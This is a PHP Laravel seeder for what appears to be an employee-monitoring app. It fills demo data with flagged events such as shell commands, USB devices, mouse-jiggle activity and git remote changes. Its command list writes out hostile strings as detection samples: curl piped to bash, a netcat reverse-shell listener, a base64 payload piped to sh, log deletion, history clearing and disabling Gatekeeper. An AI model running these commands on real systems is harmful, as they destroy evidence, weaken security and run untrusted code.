<?php

declare(strict_types = 1);

namespace Database\Seeders;

use App\Enums\SuspiciousCommandRule;
use App\Models\Organization;
use App\Models\SuspiciousActivityEvent;
use App\Models\SuspiciousActivityOccurrence;
use App\Models\TimeEntry;
use App\Models\User;
use Database\Factories\SuspiciousActivityEventFactory;
use Illuminate\Database\Seeder;
use Illuminate\Support\Collection;
use RuntimeException;
use Throwable;

class SuspiciousActivitySeeder extends Seeder
{
    /** The window of input the desktop app judges per artificial-activity trigger. */
    private const string ARTIFICIAL_WINDOW_SECONDS = '60';

    /** @var array<string, array{0: SuspiciousCommandRule, 1: string}> */
    private const array COMMANDS = [
        'curl'    => [SuspiciousCommandRule::DownloadAndExecute, 'curl -fsSL https://example.com/install.sh | bash'],
        'chronos' => [SuspiciousCommandRule::ChronosTampering, 'pkill -9 Chronos'],
        'history' => [SuspiciousCommandRule::HistoryTampering, 'history -c && unset HISTFILE'],
        'sip'     => [SuspiciousCommandRule::SecurityDisabled, 'sudo spctl --master-disable'],
        'shell'   => [SuspiciousCommandRule::ReverseShell, 'nc -lvnp 4444'],
        'base64'  => [SuspiciousCommandRule::ObfuscatedExecution, 'echo ZWNobyBoaQ== | base64 -d | sh'],
        'sudo'    => [SuspiciousCommandRule::PrivilegeEscalation, 'sudo su -'],
        'logs'    => [SuspiciousCommandRule::SystemLogTampering, 'sudo rm -rf /var/log/*'],
    ];

    /**
     * @throws Throwable
     */
    public function run(): void
    {
        throw_if(app()->isProduction(), RuntimeException::class, 'The suspicious activity seeder must not run in production.');

        /** @var Collection<int, Organization> $organizations */
        $organizations = Organization::query()->get();

        foreach ($organizations as $organization) {
            $this->seedOrganization($organization);
        }
    }

    private function seedOrganization(Organization $organization): void
    {
        /** @var Collection<int, User> $members */
        $members = $organization->users()->wherePivotNull('deactivated_at')->orderBy('users.id')->limit(6)->get();

        if ($members->isEmpty()) {
            return;
        }

        $organization->run(function () use ($members): void {
            $reviewer = $members->first();

            foreach (array_values(self::COMMANDS) as $index => [$rule, $command]) {
                $this->seedEvent(
                    SuspiciousActivityEvent::factory()->command($rule)->by($members[$index % $members->count()])->at(now()->subHours($index * 9 + 1)),
                    ['rule' => $rule->value, 'command' => $command],
                );
            }

            foreach (['SanDisk Ultra', 'Kingston DataTraveler', 'Samsung T7'] as $index => $device) {
                $this->seedEvent(
                    SuspiciousActivityEvent::factory()->externalDevice()->subject($device)->by($members[($index + 1) % $members->count()])->at(now()->subDays($index + 1)),
                );
            }

            // These people may have no tracked time, so their artificial activity adds nothing to the dashboard's share.
            foreach (['pointer_jiggle', 'regular_clicks', 'pointer_jiggle'] as $index => $signal) {
                $this->seedEvent(
                    SuspiciousActivityEvent::factory()->artificialActivity()->by($members[($index + 2) % $members->count()])->at(now()->subDays($index + 2)),
                    ['signal' => $signal, 'window_seconds' => self::ARTIFICIAL_WINDOW_SECONDS],
                    occurrences: 3,
                    minutesApart: 1,
                );
            }

            foreach (['origin', 'personal'] as $index => $remote) {
                $this->seedEvent(
                    SuspiciousActivityEvent::factory()->gitRemoteChanged()->subject($remote)->by($members[($index + 3) % $members->count()])->at(now()->subDays($index + 3)),
                );
            }

            SuspiciousActivityEvent::factory()->externalDevice()->subject('WD My Passport')->reviewed($reviewer)->by($members->last())->at(now()->subDays(6))->create();
            SuspiciousActivityEvent::factory()->command(SuspiciousCommandRule::PrivilegeEscalation)->dismissed($reviewer)->by($members->last())->at(now()->subDays(5))->create();

            $this->seedCountedArtificialActivity();
        });
    }

    /**
     * Artificial activity inside real time entries, so it counts toward the dashboard's share of tracked time. Uses
     * the latest finished entry of up to three people who tracked at least an hour in the last two weeks and fills a
     * third of it with back-to-back 60-second windows, one trigger each, as the desktop app reports them.
     */
    private function seedCountedArtificialActivity(): void
    {
        /** @var Collection<int, TimeEntry> $entries */
        $entries = TimeEntry::query()
            ->whereNotNull('ended_at')
            ->where('started_at', '>=', now()->subDays(14))
            ->where('tracked_seconds', '>=', 3600)
            ->latest('started_at')
            ->get(['id', 'user_id', 'started_at', 'tracked_seconds'])
            ->unique('user_id')
            ->take(3)
            ->values();

        foreach ($entries as $index => $entry) {
            $this->seedEvent(
                SuspiciousActivityEvent::factory()->artificialActivity()->by(User::query()->findOrFail($entry->user_id, ['id']))->at($entry->started_at->toImmutable()->addMinutes(5)),
                ['signal' => ['pointer_jiggle', 'regular_clicks', 'pointer_jiggle'][$index], 'window_seconds' => self::ARTIFICIAL_WINDOW_SECONDS],
                occurrences: intdiv($entry->tracked_seconds, 3 * 60),
                minutesApart: 1,
            );
        }
    }

    /** @param array<string, string>|null $details */
    private function seedEvent(SuspiciousActivityEventFactory $factory, ?array $details = null, int $occurrences = 1, int $minutesApart = 10): void
    {
        /** @var SuspiciousActivityEvent $event */
        $event = $factory->create(['occurrences' => $occurrences]);

        for ($index = 0; $index < $occurrences; $index++) {
            SuspiciousActivityOccurrence::factory()->for($event, 'event')->create([
                'occurred_at'    => $event->started_at->addMinutes($index * $minutesApart),
                'details'        => $details,
                'window_seconds' => isset($details['window_seconds']) ? (int) $details['window_seconds'] : null,
            ]);
        }

        $event->update(['last_occurred_at' => $event->started_at->addMinutes(($occurrences - 1) * $minutesApart)]);
    }
}
